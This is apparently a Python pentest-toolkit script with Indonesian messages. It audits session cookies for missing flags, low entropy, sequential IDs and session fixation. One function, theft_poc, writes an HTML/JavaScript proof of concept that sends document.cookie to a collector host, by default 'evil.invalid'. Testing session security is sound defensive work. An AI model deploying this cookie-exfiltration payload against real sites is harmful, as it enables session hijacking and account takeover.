#!/usr/bin/env python3
"""session-cookie-security - read session behaviour, not just flags.

Takes a login response and reports cookie flags, entropy and predictability,
then runs the two tests that matter: does the session id rotate on login, and can
a pre-auth cookie be promoted. Also builds the theft PoC when HttpOnly is absent.
"""
import argparse
import json
import math
import os
import re
import sys
from collections import Counter

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

SESSION_NAMES = re.compile(r"(sess|sid|jsessionid|phpsessid|connect\.sid|auth|token)",
                           re.I)


def cookies(resp):
    out = {}
    raw = resp.h("set-cookie")
    for part in raw.split(","):
        part = part.strip()
        if "=" not in part:
            continue
        name = part.split("=")[0].strip()
        value = part.split("=", 1)[1].split(";")[0].strip()
        flags = [f for f in ("secure", "httponly", "samesite") if f in part.lower()]
        same = re.search(r"samesite=(\w+)", part, re.I)
        out[name] = {"value": value, "flags": flags,
                     "samesite": same.group(1).lower() if same else None}
    return out


def entropy(s):
    if not s:
        return 0.0
    c = Counter(s)
    n = len(s)
    return -sum((v / n) * math.log2(v / n) for v in c.values())


def looks_sequential(values):
    if len(values) < 3:
        return False
    try:
        nums = [int(v, 16) if re.fullmatch(r"[0-9a-f]+", v, re.I) else int(v)
                for v in values]
    except Exception:
        return False
    diffs = {nums[i + 1] - nums[i] for i in range(len(nums) - 1)}
    return len(diffs) == 1 and abs(list(diffs)[0]) <= 4


def theft_poc(target, cookie_name, collector):
    return f"""<!-- session theft: korban sudah login, buka halaman ini -->
<script>
fetch('{target}', {{credentials:'include'}})
  .then(r => r.text())
  .then(t => fetch('{collector}/?c=' + encodeURIComponent(document.cookie) +
                   '&len=' + t.length));
</script>
<!-- {cookie_name} tidak HttpOnly -> document.cookie berisi nilainya -->"""


def run(a):
    log.banner("session cookie")
    if a.login:
        pre = net.get(a.url, timeout=a.timeout) if a.url else None
        pre_cookies = cookies(pre) if pre else {}
        body = a.data or ""
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        post = net.post(a.login, data=body, headers=headers, timeout=a.timeout)
        post_cookies = cookies(post)
        log.info(f"status login {post.status}")

        for name, info in post_cookies.items():
            flag = ", ".join(info["flags"]) or "TANPA FLAG"
            log.ok(f"{name}: {info['value'][:24]}… entropi {entropy(info['value']):.1f} "
                   f"[{flag}]")
            if info["samesite"]:
                log.raw(f"    SameSite={info['samesite']}")
            if "httponly" not in info["flags"]:
                log.warn(f"    {name} tanpa HttpOnly -> document.cookie bisa dibaca")
            if "secure" not in info["flags"]:
                log.warn(f"    {name} tanpa Secure -> bocor lewat HTTP")
            if len(info["value"]) < 16 or entropy(info["value"]) < 3.0:
                log.warn(f"    {name} pendek/low-entropy -> kandidat predictable")

        if a.url and pre_cookies:
            same = {n for n in post_cookies if n in pre_cookies and
                    post_cookies[n]["value"] == pre_cookies[n]["value"]}
            if same:
                log.warn(f"session TIDAK rotasi: {', '.join(sorted(same))} "
                         "sama sebelum dan sesudah login -> fixation")
            else:
                log.ok("session rotasi setelah login")

        if a.poc and post_cookies:
            name = next(iter(post_cookies))
            open(a.poc, "w").write(theft_poc(a.url or a.login, name,
                                             a.collector or "evil.invalid"))
            log.ok(f"PoC -> {a.poc}")

        if a.evidence:
            log.save(a.evidence, "cookies.json",
                     json.dumps({k: {"flags": v["flags"], "len": len(v["value"])}
                                 for k, v in post_cookies.items()}, indent=2))
        return 0

    if not a.url:
        log.err("--url halaman atau --login endpoint + --data")
        return 1
    r = net.get(a.url, timeout=a.timeout)
    found = cookies(r)
    if not found:
        log.warn("nol Set-Cookie di respons")
    for name, info in found.items():
        log.ok(f"{name}: {', '.join(info['flags']) or 'TANPA FLAG'}")
    return 0


def add_args(p):
    p.add_argument("--url", default="")
    p.add_argument("--login", default="")
    p.add_argument("--data", default="")
    p.add_argument("--poc", default="")
    p.add_argument("--collector", default="")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="session_cookie", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
